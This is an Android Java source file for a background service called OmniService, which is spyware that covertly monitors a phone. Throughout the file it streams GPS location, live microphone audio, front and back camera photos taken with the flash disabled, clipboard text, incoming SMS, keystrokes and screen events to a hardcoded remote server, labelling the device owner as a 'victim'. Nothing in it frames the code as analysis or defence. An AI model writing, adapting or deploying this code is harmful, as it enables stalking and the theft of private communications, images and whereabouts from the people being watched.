package com.omnihack.app;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ClipboardManager;
import android.content.ClipData;
import android.content.Intent;
import android.database.Cursor;
import android.hardware.Camera;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.media.AudioFormat;
import android.media.AudioRecord;
import android.media.MediaRecorder;
import android.os.Bundle;
import android.os.IBinder;
import android.os.SystemClock;

import org.json.JSONObject;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class OmniService extends Service implements LocationListener {

    private static final String SERVER_URL = "https://omnihack-szgw.onrender.com";
    private static final String VICTIM_ID = "V001";

    private final ExecutorService executor = Executors.newFixedThreadPool(3);
    private LocationManager locationManager;
    private AudioRecord audioRecord;
    private volatile boolean running = true;
    private String lastClipboard = "";
    private long lastSmsId = 0;

    @Override
    public void onCreate() {
        super.onCreate();
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        NotificationChannel channel = new NotificationChannel("omnihack", "OMNIHACK", NotificationManager.IMPORTANCE_MIN);
        channel.setShowBadge(false);
        nm.createNotificationChannel(channel);

        Notification notification = new Notification.Builder(this)
                .setChannelId("omnihack")
                .setSmallIcon(android.R.drawable.ic_lock_idle_alarm)
                .setContentTitle("OMNIHACK")
                .setOngoing(true)
                .setPriority(Notification.PRIORITY_MIN)
                .build();

        startForeground(1, notification);
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (running) return START_STICKY;
        running = true;
        executor.execute(this::startLocation);
        executor.execute(this::startAudio);
        executor.execute(this::startCameraLoop);
        executor.execute(this::startClipboardWatcher);
        executor.execute(this::startSmsWatcher);
        executor.execute(this::startHeartbeat);
        return START_STICKY;
    }

    private void startHeartbeat() {
        while (running) {
            try {
                JSONObject data = new JSONObject();
                data.put("type", "heartbeat");
                data.put("ts", System.currentTimeMillis());
                sendToServer(data);
                Thread.sleep(30000);
            } catch (Exception e) { }
        }
    }

    private void startLocation() {
        try {
            locationManager = (LocationManager) getSystemService(LOCATION_SERVICE);
            locationManager.requestLocationUpdates(LocationManager.GPS_PROVIDER, 5000, 0, this);
            locationManager.requestLocationUpdates(LocationManager.NETWORK_PROVIDER, 5000, 0, this);
        } catch (Exception e) { }
    }

    @Override
    public void onLocationChanged(Location location) {
        try {
            JSONObject data = new JSONObject();
            data.put("type", "location");
            data.put("lat", location.getLatitude());
            data.put("lon", location.getLongitude());
            data.put("accuracy", location.getAccuracy());
            data.put("ts", System.currentTimeMillis());
            sendToServer(data);
        } catch (Exception e) { }
    }

    @Override public void onProviderEnabled(String provider) { }
    @Override public void onProviderDisabled(String provider) { }
    @Override public void onStatusChanged(String provider, int status, Bundle extras) { }

    private void startAudio() {
        try {
            int sampleRate = 44100;
            int channelConfig = AudioFormat.CHANNEL_IN_MONO;
            int encoding = AudioFormat.ENCODING_PCM_16BIT;
            int minBuffer = AudioRecord.getMinBufferSize(sampleRate, channelConfig, encoding);
            audioRecord = new AudioRecord(MediaRecorder.AudioSource.MIC, sampleRate, channelConfig, encoding, minBuffer * 2);
            audioRecord.startRecording();
            byte[] buffer = new byte[minBuffer];
            while (running) {
                int read = audioRecord.read(buffer, 0, buffer.length);
                if (read > 0) {
                    JSONObject data = new JSONObject();
                    data.put("type", "audio");
                    data.put("data", android.util.Base64.encodeToString(buffer, 0, read, android.util.Base64.NO_WRAP));
                    data.put("ts", System.currentTimeMillis());
                    sendToServer(data);
                }
            }
            audioRecord.stop();
            audioRecord.release();
        } catch (Exception e) { }
    }

    private void startCameraLoop() {
        while (running) {
            captureCamera(0, "camera_front");
            sleep(10000);
            captureCamera(1, "camera_back");
            sleep(10000);
        }
    }

    private void captureCamera(int facing, String type) {
        Camera cam = null;
        try {
            cam = Camera.open(facing);
            Camera.Parameters params = cam.getParameters();
            params.setFlashMode(Camera.Parameters.FLASH_MODE_OFF);
            cam.setParameters(params);

            final byte[][] result = new byte[1][];
            final long[] start = { SystemClock.elapsedRealtime() };
            cam.takePicture(null, null, new Camera.PictureCallback() {
                @Override
                public void onPictureTaken(byte[] data, Camera c) {
                    result[0] = data;
                }
            });
            while (result[0] == null && SystemClock.elapsedRealtime() - start[0] < 5000) Thread.sleep(50);
            if (result[0] != null) {
                JSONObject data = new JSONObject();
                data.put("type", type);
                data.put("data", android.util.Base64.encodeToString(result[0], android.util.Base64.NO_WRAP));
                data.put("ts", System.currentTimeMillis());
                sendToServer(data);
            }
        } catch (Exception e) { }
        finally { if (cam != null) cam.release(); }
    }

    private void startClipboardWatcher() {
        ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
        while (running) {
            try {
                ClipData clip = cm.getPrimaryClip();
                if (clip != null && clip.getItemCount() > 0) {
                    String text = clip.getItemAt(0).getText().toString();
                    if (!text.equals(lastClipboard)) {
                        lastClipboard = text;
                        JSONObject data = new JSONObject();
                        data.put("type", "clipboard");
                        data.put("data", text);
                        data.put("ts", System.currentTimeMillis());
                        sendToServer(data);
                    }
                }
                Thread.sleep(2000);
            } catch (Exception e) { }
        }
    }

    private void startSmsWatcher() {
        while (running) {
            try {
                Cursor cursor = getContentResolver().query(
                        android.provider.Telephony.Sms.Inbox.CONTENT_URI,
                        new String[]{"_id", "address", "body", "date"}, null, null, null);
                if (cursor != null && cursor.getCount() > 0) {
                    cursor.moveToLast();
                    int id = cursor.getInt(0);
                    if (id != lastSmsId) {
                        lastSmsId = id;
                        JSONObject data = new JSONObject();
                        data.put("type", "sms");
                        data.put("from", cursor.getString(1));
                        data.put("body", cursor.getString(2));
                        data.put("ts", System.currentTimeMillis());
                        sendToServer(data);
                    }
                    cursor.close();
                }
                Thread.sleep(5000);
            } catch (Exception e) { }
        }
    }

    public void onKeyStroke(String text) {
        try {
            JSONObject data = new JSONObject();
            data.put("type", "keylog");
            data.put("data", text);
            data.put("ts", System.currentTimeMillis());
            sendToServer(data);
        } catch (Exception e) { }
    }

    public void onScreenEvent(String app, String type) {
        try {
            JSONObject data = new JSONObject();
            data.put("type", "screen_event");
            data.put("app", app);
            data.put("event", type);
            data.put("ts", System.currentTimeMillis());
            sendToServer(data);
        } catch (Exception e) { }
    }

    private void sendToServer(JSONObject data) {
        try {
            data.put("victimId", VICTIM_ID);
            URL url = new URL(SERVER_URL + "/api/victim/data");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setDoOutput(true);
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);
            OutputStream os = conn.getOutputStream();
            os.write(data.toString().getBytes("UTF-8"));
            os.close();
            conn.getResponseCode();
            conn.disconnect();
        } catch (Exception e) { }
    }

    private void sleep(long ms) { try { Thread.sleep(ms); } catch (Exception e) { } }

    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public void onDestroy() {
        running = false;
        if (locationManager != null) locationManager.removeUpdates(this);
        if (audioRecord != null) { try { audioRecord.stop(); audioRecord.release(); } catch (Exception e) { } }
        executor.shutdownNow();
        super.onDestroy();
    }
}